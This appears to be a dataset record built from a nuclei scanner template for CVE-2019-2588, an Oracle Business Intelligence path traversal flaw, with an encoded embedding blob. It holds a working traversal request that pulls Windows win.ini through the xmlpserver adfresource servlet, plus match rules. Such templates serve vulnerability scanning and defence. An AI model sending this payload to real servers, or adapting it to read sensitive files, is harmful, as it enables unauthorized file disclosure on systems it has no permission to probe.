# Slot: dbb9eed5fccc2347
## Domain
security/nuclei/medium

## Invariant
Oracle Business Intelligence - Path Traversal

## Context
tags: cve, cve2019, oracle, lfi, vkev, vuln
cwe: 
provenance: nuclei-templates/http/cves/2019/CVE-2019-2588.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/xmlpserver/servlet/adfresource?format=aaaaaaaaaaaaaaa&documentId=..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5C..%5CWindows%5Cwin.ini']

## Gate
- word part=body values=['for 16-bit app support'] cond=or
- status part=body values=[200] cond=or

## Embedding
+Nj57RvsAxIA/gjuEP37CO0LEfsN/Rbw9xUU8PfMBPr9+goJ8wUOARQB/AP69gP+BQX4Bf4KBQMYDAQKEATBEgf+/efuBPT6ARkXGQnx/fr0CvT8/QfyDyf1AvYWB/D4AvAEf+sM8vwSAP7i/v4J/h7gAQUGEewO//Ea+/oIEyD8FQ0B7AD+Affu+wLqBwn3BBvv9wniBBXu9+sFEAvmEQnu7T0FyAYOB/wB+/wBAwPtEfYTAffvCgUG8PwG9vL8+w4L/AQGAvAg/fcPz+D34gACBv8P9fgI8wwUAOsN9o779P/p/P8O9Q4MFe/j//4Z9+0N9u7k2wsKPe4N+RkeBeAZ7wwR//30APvwCfQI5xD9AxMGDhTq+/r19wYI9wYO/Qz+KOz2FPf0DwnmDv7/Afr2A/YPDfMl9gDk5/EcCqMMIQbzBRLg7/0BA/vsAAcq9wgF+AtBDvX58AYFBAMAIQESDwwYAPQLA/4KAOgO///6GPnxDBIOCOfy9Qz2EQzx

## Metadata
- source: marked
- severity: medium
